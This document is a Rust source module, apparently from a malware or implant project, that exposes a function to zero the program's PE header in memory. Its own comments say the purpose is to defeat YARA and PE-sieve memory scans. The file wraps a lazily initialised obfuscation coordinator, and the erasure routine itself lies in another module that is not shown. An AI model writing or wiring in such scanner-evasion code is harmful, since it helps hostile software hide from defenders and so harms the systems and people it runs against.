//! Evasion Integration Module
//!
//! Provides `erase_pe_headers_deferred()` — called from main.rs after all
//! worker threads are alive to zero the PE header in memory.
//!
//! NOTE: MasterEvasionController and related orchestration was removed —
//! it had no callers in main.rs. erase_pe_headers_deferred() is the only
//! live export.

use crate::security::obfuscation::{initialize_global_obfuscation, ObfuscationCoordinator};
use log::debug;
use std::sync::{Arc, Mutex};
use once_cell::sync::Lazy;
use tokio::sync::RwLock;

struct HeaderEraseController {
    obfuscation_coordinator: Arc<Mutex<ObfuscationCoordinator>>,
}

impl HeaderEraseController {
    async fn new() -> Self {
        let obfuscation_coordinator = initialize_global_obfuscation().await;
        Self { obfuscation_coordinator }
    }

    fn erase_headers_deferred(&self) {
        if let Ok(mut coordinator) = self.obfuscation_coordinator.lock() {
            coordinator.erase_headers_deferred();
            debug!("[evasion] PE header erasure deferred — queued");
        }
    }
}

static GLOBAL_HEADER_ERASER: Lazy<RwLock<Option<HeaderEraseController>>> =
    Lazy::new(|| RwLock::new(None));

async fn ensure_initialized() {
    {
        let guard = GLOBAL_HEADER_ERASER.read().await;
        if guard.is_some() {
            return;
        }
    }
    let controller = HeaderEraseController::new().await;
    let mut guard = GLOBAL_HEADER_ERASER.write().await;
    if guard.is_none() {
        *guard = Some(controller);
    }
}

/// Trigger deferred PE header erasure.
///
/// Call ONLY after all worker threads are alive (main.rs phase init complete).
/// Zeros the PE header in memory — defeats YARA/PE-sieve memory scans.
pub async fn erase_pe_headers_deferred() {
    ensure_initialized().await;
    let guard = GLOBAL_HEADER_ERASER.read().await;
    if let Some(ref controller) = *guard {
        controller.erase_headers_deferred();
    }
}
